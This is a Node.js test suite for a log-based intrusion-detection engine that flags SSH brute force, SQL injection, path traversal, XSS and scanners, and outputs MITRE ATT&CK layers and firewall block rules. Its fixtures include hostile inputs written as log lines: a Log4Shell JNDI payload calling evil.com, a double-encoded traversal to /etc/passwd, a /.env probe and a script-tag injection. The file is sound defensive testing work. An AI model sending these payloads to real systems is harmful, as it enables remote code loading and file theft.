"use strict";

const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const { analyzeLogs, renderIncidentHtml, renderMitreNavigatorLayer } = require("./engine");

test("sliding time-window suppresses slow dispersed SSH failures while Sigma rules & MITRE Navigator work", () => {
  // 5 SSH failures spaced 10 minutes apart -> must NOT trigger 60s SSH-BRUTE
  const slowLogs = [
    "Dec 27 08:00:01 srv sshd[1]: Failed password for root from 198.51.100.88 port 1 ssh2",
    "Dec 27 08:10:01 srv sshd[1]: Failed password for root from 198.51.100.88 port 2 ssh2",
    "Dec 27 08:20:01 srv sshd[1]: Failed password for root from 198.51.100.88 port 3 ssh2",
    "Dec 27 08:30:01 srv sshd[1]: Failed password for root from 198.51.100.88 port 4 ssh2",
    "Dec 27 08:40:01 srv sshd[1]: Failed password for root from 198.51.100.88 port 5 ssh2",
    '198.51.100.99 - - [27/Dec/2026:09:00:01 +0700] "GET /?x=${jndi:ldap://evil.com/a} HTTP/1.1" 400 10 "-" "Mozilla"',
  ].join("\n");
  const r = analyzeLogs(slowLogs, { bruteThreshold: 5, windowSeconds: 60 });
  const ids = new Set(r.alerts.map((a) => a.id));
  assert.ok(!ids.has("SSH-BRUTE"), "Dispersed SSH fails should not trigger 60s sliding-window brute-force");
  assert.ok(ids.has("SIGMA-LOG4SHELL"), "Sigma rule should catch Log4Shell payload");

  const nav = renderMitreNavigatorLayer(r);
  assert.equal(nav.domain, "enterprise-attack");
  assert.equal(nav.versions.layer, "4.5");
  assert.ok(nav.techniques.some((t) => t.techniqueID === "T1190" && t.color === "#ef4444"));

  const medOnly = analyzeLogs('198.51.100.7 - - [27/Dec/2026:09:00:02 +0700] "GET / HTTP/1.1" 200 10 "-" "nmap/7.94"');
  const medNav = renderMitreNavigatorLayer(medOnly);
  assert.ok(medNav.techniques.some((t) => t.techniqueID === "T1595.002" && t.color === "#eab308"), "MEDIUM alerts must map to #eab308");
});

test("detects SQLi, CMDi, LFI, XSS, Sensitive probe, Scanner, Fuzzing, and SSH Compromise on demo log", () => {
  const sample = fs.readFileSync(path.join(__dirname, "samples", "demo-attack.log"), "utf8");
  const report = analyzeLogs(sample);

  assert.ok(report.meta.webEvents >= 18);
  assert.ok(report.meta.sshEvents === 7);

  const ids = new Set(report.alerts.map((a) => a.id));
  for (const expected of ["WEB-SQLI", "WEB-CMDI", "WEB-LFI", "WEB-XSS", "WEB-SENSITIVE", "WEB-SCANNER", "WEB-FUZZ", "SSH-BRUTE", "SSH-COMPROMISE"]) {
    assert.ok(ids.has(expected), `Expected alert ${expected} to be detected`);
  }

  assert.ok(report.counts.CRITICAL >= 3);
  assert.ok(report.topIps.length >= 3);
  assert.ok(report.byTactic["Initial Access"] >= 1);
  assert.ok(report.byTactic["Credential Access"] >= 1);
  assert.ok(report.defenseRules.blockedIps.length >= 3);
  assert.ok(report.defenseRules.iptables.includes("iptables -I INPUT -s"));
  assert.ok(report.defenseRules.nginx.includes("deny "));
});

test("produces zero alerts for benign traffic", () => {
  const clean = [
    '10.0.0.5 - - [27/Dec/2026:09:00:01 +0700] "GET /index.html HTTP/1.1" 200 2048 "-" "Mozilla/5.0"',
    'Dec 27 09:01:00 srv sshd[900]: Accepted publickey for admin from 10.0.0.5 port 51200 ssh2',
  ].join("\n");
  const report = analyzeLogs(clean);
  assert.equal(report.alerts.length, 0);
  assert.equal(report.meta.parsedLines, 2);
});

test("parses Ubuntu 24.04 ISO-8601 auth.log timestamps and double-encoded LFI", () => {
  const logs = [
    '198.51.100.5 - - [27/Dec/2026:09:00:01 +0700] "GET /dl?f=%252e%252e%252fetc%252fpasswd HTTP/1.1" 403 120 "-" "Mozilla"',
    '2001:db8::42 - - [27/Dec/2026:09:00:02 +0700] "GET /.env HTTP/1.1" 404 120 "-" "Mozilla"',
    '2026-12-27T09:01:01.123456+07:00 srv sshd[100]: Failed password for root from 2001:db8::99 port 40001 ssh2',
    '2026-12-27T09:01:02.123456+07:00 srv sshd[100]: Failed password for root from 2001:db8::99 port 40002 ssh2',
    '2026-12-27T09:01:03.123456+07:00 srv sshd[100]: Failed password for root from 2001:db8::99 port 40003 ssh2',
    '2026-12-27T09:01:04.123456+07:00 srv sshd[100]: Failed password for root from 2001:db8::99 port 40004 ssh2',
    '2026-12-27T09:01:05.123456+07:00 srv sshd[100]: Failed password for root from 2001:db8::99 port 40005 ssh2',
  ].join("\n");
  const report = analyzeLogs(logs);
  const ids = new Set(report.alerts.map((a) => a.id));
  assert.ok(ids.has("WEB-LFI"));
  assert.ok(ids.has("WEB-SENSITIVE"));
  assert.ok(ids.has("SSH-BRUTE"));
});

test("renders incident HTML report safely", () => {
  const report = analyzeLogs('1.2.3.4 - - [27/Dec/2026:09:00:01 +0700] "GET /?x=<script>alert(1)</script> HTTP/1.1" 200 10 "-" "Mozilla"');
  const html = renderIncidentHtml(report);
  assert.ok(html.includes("SentinelLog"));
  assert.ok(!html.includes("<script>alert(1)</script>"));
});
